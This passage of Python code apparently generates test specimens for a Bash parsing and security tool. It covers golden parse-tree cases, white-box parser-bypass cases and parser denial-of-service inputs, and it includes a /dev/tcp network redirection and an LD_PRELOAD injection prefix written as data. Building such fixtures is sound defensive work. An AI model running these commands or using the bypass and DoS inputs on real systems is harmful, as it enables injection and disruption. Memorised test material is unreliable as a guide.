    ) -> None:
        base_assert = {
            "construct": construct,
            "must_parse_cleanly": True,
            "expected_commands": [],
            "required_node_kinds": [],
            "expected_operators": [],
            "expected_assignments": [],
            "expected_redirections": [],
            "expected_heredocs": [],
            "expected_word_parts": [],
            "expected_cmd_subst_commands": [],
            "forbidden_commands": [],
        }
        base_assert.update(expected_ast)
        items.append(
            make_specimen(
                spec_id=spec_id,
                category="cat2_golden_ast",
                variant=g.variant,
                seed=g.seed,
                technique=construct,
                description=description,
                payload=script,
                tier=0,
                is_malicious=False,
                extra={"expected_ast": base_assert},
            )
        )

    # 01: Simple command
    p1 = f"/var/log/{g.hex_token(4)}" if g.is_b else "/var/log"
    add(
        "AST_GOLD_01", "simple_command", "Basic simple command with flags and argument.",
        f"ls -la {p1}",
        {"expected_commands": ["ls"], "required_node_kinds": ["SimpleCommand"]},
    )

    # 02: Multi-stage pipeline
    pat2 = g.marker("ERR")
    add(
        "AST_GOLD_02", "pipeline_standard", "Three-stage stdout pipeline.",
        f"cat /etc/hosts | grep -v '{pat2}' | wc -l",
        {"expected_commands": ["cat", "grep", "wc"], "required_node_kinds": ["Pipeline"], "expected_operators": ["|"]},
    )

    # 03: Stdout+stderr pipeline |&
    f3 = g.tmp_file("build.log", "log")
    add(
        "AST_GOLD_03", "pipeline_pipe_amp", "GNU Bash |& pipeline combining stdout and stderr.",
        f"make build |& tee {f3}",
        {"expected_commands": ["make", "tee"], "required_node_kinds": ["Pipeline"], "expected_operators": ["|&"]},
    )

    # 04: Negated pipeline !
    pat4 = g.marker("FAIL")
    add(
        "AST_GOLD_04", "pipeline_negated", "Negated pipeline using leading '!'.",
        f"! grep -q '{pat4}' app.log",
        {"expected_commands": ["grep"], "required_node_kinds": ["Pipeline"], "expected_operators": ["!"]},
    )

    # 05: And-Or list (&&, ||)
    f5 = g.tmp_file("cfg.ini", "ini")
    add(
        "AST_GOLD_05", "and_or_list", "Chained && and || conditional list.",
        f"test -f {f5} && echo ok || echo missing",
        {"expected_commands": ["test", "echo", "echo"], "required_node_kinds": ["List"], "expected_operators": ["&&", "||"]},
    )

    # 06: Sequential ; and background & list
    add(
        "AST_GOLD_06", "seq_and_bg_list", "Background job & followed by sequential ; command.",
        "sleep 1 & echo started; wait",
        {"expected_commands": ["sleep", "echo", "wait"], "required_node_kinds": ["List"], "expected_operators": ["&", ";"]},
    )

    # 07: Output redirections > and >>
    f7 = g.tmp_file("out.txt", "txt")
    add(
        "AST_GOLD_07", "redir_truncate_append", "Truncate (>) and append (>>) file redirections.",
        f"echo hdr > {f7} && echo row >> {f7}",
        {
            "expected_commands": ["echo", "echo"],
            "expected_redirections": [{"op": ">", "target_contains": f7}, {"op": ">>", "target_contains": f7}],
        },
    )

    # 08: Input < and stderr dup 2>&1
    f8_in = g.tmp_file("in.txt", "txt")
    f8_out = g.tmp_file("sorted.txt", "txt")
    add(
        "AST_GOLD_08", "redir_in_and_dup_stderr", "Input redirection <, output >, and 2>&1 fd duplication.",
        f"sort < {f8_in} > {f8_out} 2>&1",
        {
            "expected_commands": ["sort"],
            "expected_redirections": [{"op": "<", "target_contains": f8_in}, {"op": ">", "target_contains": f8_out}, {"op": ">&"}],
        },
    )

    # 09: Here-string <<<
    s9 = g.marker("hello world")
    add(
        "AST_GOLD_09", "here_string", "GNU Bash here-string (<<<) redirection.",
        f'tr a-z A-Z <<< "{s9}"',
        {"expected_commands": ["tr"], "expected_redirections": [{"op": "<<<"}]},
    )

    # 10: /dev/tcp/ redirection (RFC 5737 inert IP)
    ip10 = g.ip("192.0.2.10")
    port10 = g.rint(8000, 8999) if g.is_b else 8080
    add(
        "AST_GOLD_10", "redir_dev_tcp", "GNU Bash /dev/tcp/ network redirection with inert RFC 5737 IP.",
        f"exec 3<>/dev/tcp/{ip10}/{port10}",
        {
            "expected_commands": ["exec"],
            "expected_redirections": [{"op": "<>", "target_contains": f"/dev/tcp/{ip10}/{port10}"}],
        },
    )

    # 11: RS-03 Unquoted heredoc on no-op ':' MUST expose child CmdSubst
    d11 = g.heredoc_delim("EOF")
    m11 = g.marker("SYNTHETIC_UNQUOTED_HD")
    add(
        "AST_GOLD_11", "rs03_heredoc_unquoted_noop",
        "RS-03: Unquoted heredoc on no-op ':' MUST parse embedded $(...) into child CmdSubst.",
        f": <<{d11}\n$(echo {m11})\n{d11}",
        {
            "expected_commands": [":"],
            "required_node_kinds": ["Heredoc", "CmdSubst"],
            "expected_heredocs": [{"delimiter": d11, "quoted": False, "strip_tabs": False, "has_cmd_subst": True}],
            "expected_cmd_subst_commands": ["echo"],
        },
    )

    # 12: RS-03 Quoted heredoc <<'EOF' + same-line chained command
    d12 = g.heredoc_delim("EOF")
    m12_cmd = g.marker("SECOND_CMD")
    m12_dead = g.marker("dead_inner")
    add(
        "AST_GOLD_12", "rs03_heredoc_quoted_same_line_tail",
        "RS-03: Quoted heredoc <<'EOF' with same-line chained command MUST expose second command and NOT expand body.",
        f"cat <<'{d12}' >/dev/null; printf '%s\\n' {m12_cmd}\n$(fake_{m12_dead})\n{d12}",
        {
            "expected_commands": ["cat", "printf"],
            "required_node_kinds": ["Heredoc"],
            "expected_heredocs": [{"delimiter": d12, "quoted": True, "strip_tabs": False, "has_cmd_subst": False}],
            "forbidden_commands": [f"fake_{m12_dead}"],
        },
    )

    # 13: Double-quoted heredoc delimiter <<"EOF"
    d13 = g.heredoc_delim("ENDDOC")
    m13 = g.marker("inert_body")
    add(
        "AST_GOLD_13", "heredoc_double_quoted_delim",
        "Double-quoted heredoc delimiter disables body expansion.",
        f'cat <<"{d13}"\n$(noexec_{m13})\n{d13}',
        {
            "expected_commands": ["cat"],
            "required_node_kinds": ["Heredoc"],
            "expected_heredocs": [{"delimiter": d13, "quoted": True, "strip_tabs": False, "has_cmd_subst": False}],
            "forbidden_commands": [f"noexec_{m13}"],
        },
    )

    # 14: Backslash-escaped heredoc delimiter <<\EOF
    d14 = g.heredoc_delim("RAWEOF")
    m14 = g.marker("escaped_delim")
    add(
        "AST_GOLD_14", "heredoc_backslash_delim",
        "Backslash-escaped heredoc delimiter disables body expansion.",
        f"cat <<\\{d14}\n`noexec_{m14}`\n{d14}",
        {
            "expected_commands": ["cat"],
            "required_node_kinds": ["Heredoc"],
            "expected_heredocs": [{"delimiter": d14, "quoted": True, "strip_tabs": False, "has_cmd_subst": False}],
            "forbidden_commands": [f"noexec_{m14}"],
        },
    )

    # 15: Tab-stripped unquoted heredoc <<-EOF
    d15 = g.heredoc_delim("TABEOF")
    m15 = g.marker("tab_subst")
    add(
        "AST_GOLD_15", "heredoc_strip_tabs_unquoted",
        "Tab-stripped unquoted heredoc <<- strips leading TABs and exposes embedded $(...).",
        f"cat <<-{d15}\n\t$(printf '%s' {m15})\n\t{d15}",
        {
            "expected_commands": ["cat"],
            "required_node_kinds": ["Heredoc", "CmdSubst"],
            "expected_heredocs": [{"delimiter": d15, "quoted": False, "strip_tabs": True, "has_cmd_subst": True}],
            "expected_cmd_subst_commands": ["printf"],
        },
    )

    # 16: Tab-stripped quoted heredoc <<-'EOF' in pipeline
    d16 = g.heredoc_delim("PIPEHD")
    add(
        "AST_GOLD_16", "heredoc_strip_tabs_quoted_pipeline",
        "Tab-stripped quoted heredoc feeding a pipeline on the same line.",
        f"cat <<-'{d16}' | wc -l\n\trow1\n\trow2\n\t{d16}",
        {
            "expected_commands": ["cat", "wc"],
            "required_node_kinds": ["Pipeline", "Heredoc"],
            "expected_heredocs": [{"delimiter": d16, "quoted": True, "strip_tabs": True, "has_cmd_subst": False}],
        },
    )

    # 17: Multiple queued heredocs on one line
    d17a = g.heredoc_delim("HD_A")
    d17b = g.heredoc_delim("HD_B")
    m17 = g.marker("second_hd")
    add(
        "AST_GOLD_17", "heredoc_multiple_queued_same_line",
        "Two heredocs queued on a single command line consumed sequentially in FIFO order.",
        f"cat <<'{d17a}'; cat <<{d17b}\n$(ignored_first)\n{d17a}\n$(echo {m17})\n{d17b}",
        {
            "expected_commands": ["cat", "cat"],
            "required_node_kinds": ["Heredoc", "CmdSubst"],
            "expected_heredocs": [
                {"delimiter": d17a, "quoted": True, "strip_tabs": False, "has_cmd_subst": False},
                {"delimiter": d17b, "quoted": False, "strip_tabs": False, "has_cmd_subst": True},
            ],
            "expected_cmd_subst_commands": ["echo"],
            "forbidden_commands": ["ignored_first"],
        },
    )

    # 18: Subshell (...)
    add(
        "AST_GOLD_18", "subshell", "Subshell compound grouping ( ... ).",
        "(cd /tmp && ls -la)",
        {"expected_commands": ["cd", "ls"], "required_node_kinds": ["Subshell"]},
    )

    # 19: Brace group { ...; }
    f19 = g.tmp_file("run.log", "log")
    add(
        "AST_GOLD_19", "brace_group", "Brace group compound command with output redirection.",
        f"{{ echo start; echo end; }} > {f19}",
        {"expected_commands": ["echo", "echo"], "required_node_kinds": ["BraceGroup"]},
    )

    # 20: Command substitution $(...)
    v20 = g.var_name("res")
    add(
        "AST_GOLD_20", "cmd_subst_dollar_paren", "Command substitution $(...) in assignment.",
        f"{v20}=$(uname -s)",
        {
            "required_node_kinds": ["CmdSubst"],
            "expected_assignments": [[v20, "uname"]],
            "expected_cmd_subst_commands": ["uname"],
        },
    )

    # 21: Backtick command substitution `...`
    v21 = g.var_name("host")
    add(
        "AST_GOLD_21", "cmd_subst_backticks", "Legacy backtick command substitution.",
        f"{v21}=`hostname -s`",
        {
            "required_node_kinds": ["CmdSubst"],
            "expected_assignments": [[v21, "hostname"]],
            "expected_cmd_subst_commands": ["hostname"],
        },
    )

    # 22: Nested command substitutions
    m22 = g.marker("inner_val")
    add(
        "AST_GOLD_22", "cmd_subst_nested", "Nested command substitutions $(echo $(printf ...)).",
        f"echo $(echo $(printf '%s' {m22}))",
        {
            "expected_commands": ["echo"],
            "required_node_kinds": ["CmdSubst"],
            "expected_cmd_subst_commands": ["echo", "printf"],
        },
    )

    # 23: Command substitution inside double quotes
    add(
        "AST_GOLD_23", "cmd_subst_in_dquotes", "Multiple command substitutions embedded inside double quotes.",
        'echo "user=$(id -un) dir=$(pwd)"',
        {
            "expected_commands": ["echo"],
            "required_node_kinds": ["CmdSubst"],
            "expected_word_parts": ["DoubleQuoted", "CmdSubst"],
            "expected_cmd_subst_commands": ["id", "pwd"],
        },
    )

    # 24: Process substitution input <(...)
    add(
        "AST_GOLD_24", "proc_subst_input", "Input process substitutions <(...) passed to diff.",
        "diff -u <(sort a.txt) <(sort b.txt)",
        {
            "expected_commands": ["diff"],
            "required_node_kinds": ["ProcSubst"],
            "expected_cmd_subst_commands": ["sort"],
        },
    )

    # 25: Process substitution output >(...)
    add(
        "AST_GOLD_25", "proc_subst_output", "Output process substitutions >(...) passed to tee.",
        "tee >(wc -l > lines.cnt) >(md5sum > hash.txt) >/dev/null",
        {
            "expected_commands": ["tee"],
            "required_node_kinds": ["ProcSubst"],
            "expected_cmd_subst_commands": ["wc", "md5sum"],
        },
    )

    # 26: Arithmetic expansion $((...))
    a26 = g.rint(2, 9) if g.is_b else 3
    b26 = g.rint(2, 9) if g.is_b else 5
    add(
        "AST_GOLD_26", "arith_subst", "Arithmetic expansion $((...)).",
        f"echo $(( ({a26} + {b26}) * 2 ))",
        {"expected_commands": ["echo"], "required_node_kinds": ["ArithSubst"]},
    )

    # 27: Arithmetic compound command ((...))
    v27 = g.var_name("count")
    v27b = g.var_name("total")
    add(
        "AST_GOLD_27", "arith_compound_cmd", "GNU Bash arithmetic evaluation compound command ((...)).",
        f"(( {v27} += 1, {v27b} = {v27} * 4 ))",
        {"required_node_kinds": ["ArithCmd"]},
    )

    # 28: RS-02 Arithmetic array-subscript command substitution $((a[$(...)]))
    arr28 = g.var_name("arr")
    m28 = g.marker("inner_arith")
    add(
        "AST_GOLD_28", "rs02_arith_subst_array_cmdsub",
        "RS-02: Arithmetic expansion $((a[$(...)])) MUST recursively expose embedded CmdSubst.",
        f"echo $(({arr28}[$(echo {m28})]))",
        {
            "expected_commands": ["echo"],
            "required_node_kinds": ["ArithSubst", "CmdSubst"],
            "expected_cmd_subst_commands": ["echo"],
        },
    )

    # 29: RS-02 Arithmetic compound command ((arr[$(...)] = 42))
    arr29 = g.var_name("tbl")
    add(
        "AST_GOLD_29", "rs02_arith_cmd_array_cmdsub",
        "RS-02: Arithmetic compound command ((a[$(...)] = 42)) MUST expose embedded CmdSubst.",
        f"(( {arr29}[$(printf '%d' 1)] = 42 ))",
        {
            "required_node_kinds": ["ArithCmd", "CmdSubst"],
            "expected_cmd_subst_commands": ["printf"],
        },
    )

    # 30: if / elif / else / fi
    add(
        "AST_GOLD_30", "compound_if_elif_else", "Full if / elif / else / fi control structure.",
        "if [ -d /tmp ]; then echo dir; elif [ -f /tmp ]; then echo file; else echo none; fi",
        {"expected_commands": ["[", "echo", "[", "echo", "echo"], "required_node_kinds": ["CompoundIf"]},
    )

    # 31: for x in ...
    v31 = g.var_name("item")
    add(
        "AST_GOLD_31", "compound_for_wordlist", "Standard for-in loop over word list.",
        f'for {v31} in alpha beta gamma; do echo "${v31}"; done',
        {"expected_commands": ["echo"], "required_node_kinds": ["CompoundFor"]},
    )

    # 32: C-style arithmetic for ((i=0;i<3;i++))
    v32 = g.var_name("i")
    lim32 = g.rint(3, 8) if g.is_b else 3
    add(
        "AST_GOLD_32", "compound_for_arith", "GNU Bash C-style arithmetic for ((...)) loop.",
        f'for (({v32}=0; {v32}<{lim32}; {v32}++)); do printf "%d\\n" "${v32}"; done',
        {"expected_commands": ["printf"], "required_node_kinds": ["CompoundFor"]},
    )

    # 33: while loop with scoped IFS= and input redirection
    v33 = g.var_name("line")
    add(
        "AST_GOLD_33", "compound_while", "While loop with scoped IFS= read and file redirection.",
        f'while IFS= read -r {v33}; do echo "${v33}"; done < input.txt',
        {"expected_commands": ["read", "echo"], "required_node_kinds": ["CompoundWhileUntil"]},
    )

    # 34: until loop
    f34 = g.tmp_file("ready.flag", "flag")
    add(
        "AST_GOLD_34", "compound_until", "Until loop polling a file.",
        f"until test -f {f34}; do sleep 1; done",
        {"expected_commands": ["test", "sleep"], "required_node_kinds": ["CompoundWhileUntil"]},
    )

    # 35: case / esac
    v35 = g.var_name("mode")
    add(
        "AST_GOLD_35", "compound_case", "Case statement with multi-pattern arms and wildcard default.",
        f'case "${v35}" in start|run) echo go ;; stop) echo halt ;; *) echo other ;; esac',
        {"expected_commands": ["echo", "echo", "echo"], "required_node_kinds": ["CompoundCase"]},
    )

    # 36: POSIX function definition foo() { ...; }
    fn36 = g.var_name("greet")
    add(
        "AST_GOLD_36", "function_def_posix", "POSIX function definition syntax foo() { ...; }.",
        f'{fn36}() {{ local nm="$1"; echo "hi $nm"; }}',
        {"expected_commands": ["local", "echo"], "required_node_kinds": ["FunctionDef"]},
    )

    # 37: GNU Bash function definition function foo { ...; }
    fn37 = g.var_name("check_ok")
    add(
        "AST_GOLD_37", "function_def_gnu", "GNU Bash function keyword syntax without parentheses.",
        f"function {fn37} {{ return 0; }}",
        {"expected_commands": ["return"], "required_node_kinds": ["FunctionDef"]},
    )

    # 38: Extended conditional [[ ... ]]
    v38 = g.var_name("ver")
    add(
        "AST_GOLD_38", "cond_expr_double_bracket", "GNU Bash [[ ... ]] extended test with regex and &&.",
        f'[[ "${v38}" =~ ^[0-9]+\\.[0-9]+$ && -n "${v38}" ]] && echo valid',
        {"expected_commands": ["echo"], "required_node_kinds": ["CondExpr"]},
    )

    # 39: Prefix environment assignment (LD_PRELOAD)
    so39 = g.tmp_file("/tmp/x.so", "so")
    add(
        "AST_GOLD_39", "prefix_env_assignment_ld_preload", "Prefix environment assignment before simple command.",
        f"LD_PRELOAD={so39} ls -la",
        {
            "expected_commands": ["ls"],
            "expected_assignments": [["LD_PRELOAD", so39]],
        },
    )

    # 40: Multiple prefix environment assignments
    add(
        "AST_GOLD_40", "prefix_env_multiple", "Multiple prefix environment assignments before command.",
        "LC_ALL=C TZ=UTC date +%Y-%m-%d",
        {
            "expected_commands": ["date"],
            "expected_assignments": [["LC_ALL", "C"], ["TZ", "UTC"]],
        },
    )

    # 41: ANSI-C quoting $'...'
    add(
        "AST_GOLD_41", "ansi_c_quoting", "ANSI-C $'...' quoting with hex and newline escapes.",
        "printf '%s' $'hello\\x20world\\n'",
        {"expected_commands": ["printf"], "expected_word_parts": ["AnsiCQuoted"]},
    )

    # 42: Locale quoting $"..."
    v42 = g.var_name("state")
    add(
        "AST_GOLD_42", "locale_quoting", "GNU Bash locale translation quoting $\"...\".",
        f'echo $"Status: ${v42}"',
        {"expected_commands": ["echo"], "expected_word_parts": ["LocaleQuoted"]},
    )

    # 43: Mixed quoting (single, double, backslash)
    v43 = g.var_name("val")
    add(
        "AST_GOLD_43", "mixed_quoting_modes", "Single quotes, double quotes, and backslash escapes in one command.",
        f"echo 'a $notvar' \"c ${v43}\" e\\ f",
        {"expected_commands": ["echo"], "expected_word_parts": ["SingleQuoted", "DoubleQuoted", "VarExpansion"]},
    )

    # 44: Parameter expansion substring slicing ${a:1:2}
    v44 = g.var_name("word")
    add(
        "AST_GOLD_44", "param_exp_slice", "Parameter expansion substring slicing ${var:off:len}.",
        f'echo "${{{v44}:1:2}}"',
        {"expected_commands": ["echo"], "expected_word_parts": ["VarExpansion"], "expected_param_ops": ["slice"]},
    )

    # 45: Parameter expansion pattern substitution ${a//x/y}
    v45 = g.var_name("text")
    add(
        "AST_GOLD_45", "param_exp_subst_all", "Parameter expansion global replacement ${var//pat/rep}.",
        f'echo "${{{v45}//foo/bar}}"',
        {"expected_commands": ["echo"], "expected_word_parts": ["VarExpansion"], "expected_param_ops": ["subst_all"]},
    )

    # 46: Parameter expansion indirect ${!p}
    v46 = g.var_name("ref")
    t46 = g.var_name("target")
    add(
        "AST_GOLD_46", "param_exp_indirect", "Parameter expansion indirect reference ${!ref}.",
        f'{v46}={t46}; echo "${{!{v46}}}"',
        {"expected_commands": ["echo"], "expected_word_parts": ["VarExpansion"], "expected_param_ops": ["indirect"]},
    )

    # 47: Parameter expansion default ${a:-d} and assign-default ${a:=d}
    v47a = g.var_name("opt")
    v47b = g.var_name("cfg")
    add(
        "AST_GOLD_47", "param_exp_default_and_assign", "Parameter expansion :- default and := assign-default.",
        f'echo "${{{v47a}:-fallback}}" "${{{v47b}:=initval}}"',
        {"expected_commands": ["echo"], "expected_word_parts": ["VarExpansion"], "expected_param_ops": ["default", "assign_default"]},
    )

    # 48: Parameter expansion case modification ${a^^} and ${a,,}
    v48 = g.var_name("tag")
    add(
        "AST_GOLD_48", "param_exp_case_mod", "Parameter expansion case flip ${var^^} and ${var,,}.",
        f'echo "${{{v48}^^}}" "${{{v48},,}}"',
        {"expected_commands": ["echo"], "expected_word_parts": ["VarExpansion"], "expected_param_ops": ["case_upper", "case_lower"]},
    )

    # 49: Bash 5.x parameter transformation ${a@E} and ${a@Q}
    v49 = g.var_name("raw")
    add(
        "AST_GOLD_49", "param_exp_transform_at_E", "GNU Bash 5.x parameter transformation ${var@E} and ${var@Q}.",
        f'echo "${{{v49}@E}}" "${{{v49}@Q}}"',
        {"expected_commands": ["echo"], "expected_word_parts": ["VarExpansion"], "expected_param_ops": ["transform_E", "transform_Q"]},
    )

    # 50: Array declaration and ${arr[*]} / ${arr[@]}
    v50 = g.var_name("arr")
    add(
        "AST_GOLD_50", "array_and_star_at_expansion", "Indexed array literal and ${arr[*]} / ${arr[@]} expansions.",
        f'{v50}=(one two three); printf "%s\\n" "${{{v50}[*]}}" "${{{v50}[@]}}"',
        {"expected_commands": ["printf"], "expected_word_parts": ["VarExpansion"], "expected_param_ops": ["array_star", "array_at"]},
    )

    # 51: Brace expansion
    add(
        "AST_GOLD_51", "brace_expansion", "Comma and sequence brace expansions.",
        "mkdir -p build/{bin,lib,obj} && echo item_{1..4}",
        {"expected_commands": ["mkdir", "echo"], "expected_word_parts": ["BraceExpansion"]},
    )

    # 52: Globbing patterns
    add(
        "AST_GOLD_52", "glob_patterns", "Wildcard *, ?, and character class [...] globbing patterns.",
        "ls -1 /var/log/*.log /etc/host? [a-z]*.conf",
        {"expected_commands": ["ls"], "expected_word_parts": ["Glob"]},
    )

    # 53: Comments out-of-band
    c53 = g.decoy_phrase("comment note")
    add(
        "AST_GOLD_53", "comments_out_of_band", "Leading, inline, and trailing comments MUST NOT parse as commands.",
        f"# {c53}\necho ok # inline {c53}\n# trailing_fake_cmd --flag",
        {
            "expected_commands": ["echo"],
            "forbidden_commands": ["trailing_fake_cmd"],
            "expected_comments_min": 3,
        },
    )

    # 54: Backslash line continuations
    add(
        "AST_GOLD_54", "line_continuations", "Unquoted backslash-newline line continuations joining one SimpleCommand.",
        "echo alpha \\\n  beta \\\n  gamma",
        {"expected_commands": ["echo"], "required_node_kinds": ["SimpleCommand"]},
    )

    # 55: Parameter prefix/suffix trimming (#, ##, %, %%)
    v55 = g.var_name("filepath")
    add(
        "AST_GOLD_55", "param_exp_trim", "Prefix/suffix pattern trimming ${v##*/} and ${v%.tar.gz}.",
        f'echo "${{{v55}##*/}}" "${{{v55}%.tar.gz}}"',
        {"expected_commands": ["echo"], "expected_word_parts": ["VarExpansion"], "expected_param_ops": ["trim_prefix", "trim_suffix"]},
    )

    # 56: Deeply composed valid compound construct
    v56 = g.var_name("x")
    add(
        "AST_GOLD_56", "composed_compound_nesting", "Valid nested if -> subshell -> for -> brace-group -> pipeline.",
        f'if true; then (for {v56} in 1 2; do {{ echo "${v56}"; }} | cat; done); fi',
        {
            "expected_commands": ["true", "echo", "cat"],
            "required_node_kinds": ["CompoundIf", "Subshell", "CompoundFor", "BraceGroup", "Pipeline"],
        },
    )

    # --- Cycle 2 White-Box Red-Team Bash AST Bypasses (AST_GOLD_57..63) ---

    # 57 (White-Box AST Bypass #6): Nested $(...) inside double quotes inside $(...)
    m57 = g.marker("inner_dq_val")
    add(
        "AST_GOLD_57", "whitebox_nested_cmdsubst_in_dquotes_in_cmdsubst",
        "White-box AST bypass: nested $(...) containing double quotes inside double quotes inside outer $(...).",
        f'echo $(echo "$(printf "%s" "{m57}")")',
        {
            "expected_commands": ["echo"],
            "required_node_kinds": ["CmdSubst"],
            "expected_word_parts": ["DoubleQuoted", "CmdSubst"],
            "expected_cmd_subst_commands": ["echo", "printf"],
        },
    )

    # 58 (White-Box AST Bypass #7): case pattern ')' inside $(...)
    pat58 = g.marker("match")
    add(
        "AST_GOLD_58", "whitebox_case_pattern_rparen_inside_cmdsubst",
        "White-box AST bypass: POSIX case arm pattern ')' inside $(...) must NOT prematurely terminate command substitution.",
        f"echo $(case {pat58} in {pat58}) printf '%s' ok ;; esac)",
        {
            "expected_commands": ["echo"],
            "required_node_kinds": ["CmdSubst", "CompoundCase"],
            "expected_cmd_subst_commands": ["printf"],
        },
    )

    # 59 (White-Box AST Bypass #8): Nested subshell ((cmd1); cmd2) vs arithmetic ((...))
    m59a = g.marker("first")
    m59b = g.marker("second")
    add(
        "AST_GOLD_59", "whitebox_nested_subshell_double_lparen",
        "White-box AST bypass: ((cmd1); cmd2) is a nested Subshell, NOT an ArithCmd.",
        f"((echo {m59a}); printf '%s' {m59b})",
        {
            "expected_commands": ["echo", "printf"],
            "required_node_kinds": ["Subshell", "List"],
        },
    )

    # 60 (White-Box AST Bypass #9): RS-02 [[ 'a[$(cmd)]' -eq 0 ]] arithmetic conditional subscript
    arr60 = g.var_name("tbl")
    m60 = g.marker("cond_arith_sub")
    op60 = g.choice(("-eq", "-ne", "-lt", "-le", "-gt", "-ge")) if g.is_b else "-eq"
    add(
        "AST_GOLD_60", "whitebox_rs02_cond_expr_arith_eq_single_quoted_subscript",
        "White-box AST bypass (RS-02): [[ 'a[$(cmd)]' -eq 0 ]] evaluates single-quoted array subscript arithmetic in GNU Bash.",
        f"[[ '{arr60}[$(printf %s {m60})]' {op60} 0 ]]",
        {
            "required_node_kinds": ["CondExpr", "CmdSubst"],
            "expected_cmd_subst_commands": ["printf"],
        },
    )

    # 61 (White-Box AST Bypass #10): Locale quote $"..." with nested $(echo "inner")
    m61 = g.marker("loc_inner")
    add(
        "AST_GOLD_61", "whitebox_locale_quote_nested_cmdsubst_with_dquotes",
        'White-box AST bypass: GNU Bash locale quote $"..." containing $(...) with inner double quotes.',
        f'echo $"prefix $(printf "%s" "{m61}")"',
        {
            "expected_commands": ["echo"],
            "required_node_kinds": ["CmdSubst"],
            "expected_word_parts": ["LocaleQuoted", "CmdSubst"],
            "expected_cmd_subst_commands": ["printf"],
        },
    )

    # 62 (White-Box AST Bypass #11): Heredoc containing literal ')' inside $(...)
    d62 = g.heredoc_delim("HDPAREN")
    m62 = g.marker("payload")
    add(
        "AST_GOLD_62", "whitebox_heredoc_with_rparen_inside_cmdsubst",
        "White-box AST bypass: heredoc body containing literal ')' inside $(...) must NOT terminate command substitution.",
        f"echo $(cat <<{d62}\n{m62})tail\n{d62}\n)",
        {
            "expected_commands": ["echo"],
            "required_node_kinds": ["CmdSubst", "Heredoc"],
            "expected_cmd_subst_commands": ["cat"],
            "expected_heredocs": [{"delimiter": d62, "quoted": False, "strip_tabs": False, "has_cmd_subst": False}],
        },
    )

    # 63 (White-Box AST Bypass #12): RS-02 nested array subscript assignment a['b[$(cmd)]']=1
    arr63a = g.var_name("outer")
    arr63b = g.var_name("inner")
    m63 = g.marker("nest_sub")
    add(
        "AST_GOLD_63", "whitebox_rs02_nested_array_subscript_assignment",
        "White-box AST bypass (RS-02): nested bracket array subscript assignment a['b[$(cmd)]']=1 exposes embedded CmdSubst.",
        f"{arr63a}['{arr63b}[$(printf %s {m63})]']=1",
        {
            "required_node_kinds": ["Assignment", "CmdSubst"],
            "expected_assignments": [[arr63a, "1"]],
            "expected_cmd_subst_commands": ["printf"],
        },
    )

    return items


# =============================================================================
# CATEGORY 3: H2 Pathological Parser-DoS Bombs (14 stress fixtures)
# =============================================================================

def generate_cat3_dos(g: ArenaRNG) -> List[Dict[str, Any]]:
    items: List[Dict[str, Any]] = []

    def add(
        spec_id: str,
        technique: str,
        description: str,
        payload: bytes | str,
        expected_guard: str,
    ) -> None:
        items.append(
            make_specimen(
                spec_id=spec_id,
                category="cat3_parser_dos",
                variant=g.variant,
                seed=g.seed,
                technique=technique,
                description=description,
                payload=payload,
                tier=4,
                is_malicious=True,
                extra={
                    "expected_no_crash": True,
                    "expected_no_hang": True,
                    "expected_guard": expected_guard,
                },
            )
        )

    # DOS_BOMB_01: 300-deep nested $($(...))
    d1 = g.rint(280, 340) if g.is_b else 300
    leaf1 = g.marker("ok")
    add(
        "DOS_BOMB_01", "deep_cmdsubst_nesting",
        f"{d1}-deep nested $(...) command substitution recursion bomb.",
        "$(" * d1 + f"echo {leaf1}" + ")" * d1,
        "max_ast_depth",
    )

    # DOS_BOMB_02: 300-deep nested (((...)))
    d2 = g.rint(280, 340) if g.is_b else 300
    add(
        "DOS_BOMB_02", "deep_subshell_nesting",
        f"{d2}-deep nested subshell (...) recursion bomb.",
        "(" * d2 + "true" + ")" * d2,
        "max_ast_depth",
    )

    # DOS_BOMB_03: 300-deep nested { { ... } }
    d3 = g.rint(280, 340) if g.is_b else 300
    add(
        "DOS_BOMB_03", "deep_brace_group_nesting",
        f"{d3}-deep nested brace group {{ ...; }} recursion bomb.",
        "{ " * d3 + "true;" + " }" * d3,
        "max_ast_depth",
    )

    # DOS_BOMB_04: 200-deep nested quotes & backticks/cmdsubst
    d4 = g.rint(185, 220) if g.is_b else 200
    parts4: List[str] = []
    for i in range(d4):
        parts4.append('"$(echo ' if i % 2 == 0 else "'x'; `printf ")
    parts4.append(g.marker("q"))
    for i in range(d4 - 1, -1, -1):
        parts4.append(')"' if i % 2 == 0 else "`")
    add(
        "DOS_BOMB_04", "deep_nested_quotes_backticks",
        f"{d4}-deep alternating nested double-quotes, $(...), and backticks.",
        "".join(parts4),
        "max_ast_depth",
    )

    # DOS_BOMB_05: 80,000-token storm (> MAX_TOKENS = 65,536)
    n5 = g.rint(78000, 84000) if g.is_b else 80000
    tok5 = g.choice(("a", "b", "x", ":")) if g.is_b else "a"
    # Each "a;" is 2 tokens -> n5 // 2 pairs = n5 tokens
    add(
        "DOS_BOMB_05", "token_storm_80k",
        f"~{n5}-token storm exceeding 65,536 token budget.",
        f"{tok5};" * (n5 // 2),
        "max_tokens",
    )

    # DOS_BOMB_06: 300 KiB oversized paste (> 256 KiB cap)
    sz6 = g.rint(295_000, 320_000) if g.is_b else 307_200
    chunk6 = f"echo {g.hex_token(8)}; " if g.is_b else "echo pad12345; "
    pay6 = (chunk6 * (sz6 // len(chunk6) + 1))[:sz6]
    add(
        "DOS_BOMB_06", "oversized_paste_300kib",
        f"Oversized {sz6}-byte paste exceeding 256 KiB hard input cap.",
        pay6,
        "max_input_bytes_truncated",
    )

    # DOS_BOMB_07: Unclosed heredoc + 200 KiB body
    d7 = g.heredoc_delim("UNCLOSED_EOF")
    line7 = (f"data_{g.hex_token(8)}_line " * 4 + "\n") if g.is_b else ("heredoc_payload_line_0123456789 " * 3 + "\n")
    body7 = (line7 * (204_800 // len(line7) + 1))[:204_800]
    add(
        "DOS_BOMB_07", "unclosed_heredoc_200kib",
        "Unclosed heredoc with 200 KiB body testing EOF recovery and heredoc budget.",
        f"cat <<{d7}\n{body7}",
        "unclosed_heredoc_or_budget",
    )

    # DOS_BOMB_08: Malformed truncated UTF-8 bytes
    bad_utf8_units = [
        b"\x80", b"\xbf", b"\xc0\xaf", b"\xc1\xbf",
        b"\xe0\x80\xaf", b"\xe2\x80", b"\xed\xa0\x80", b"\xed\xbf\xbf",
        b"\xf0\x9f\x98", b"\xf4\x90\x80\x80", b"\xfe\xff", b"\xc2",
    ]
    if g.is_b:
        seq8 = b"echo " + b"".join(g.choice(bad_utf8_units) for _ in range(1200)) + b" ; ls"
    else:
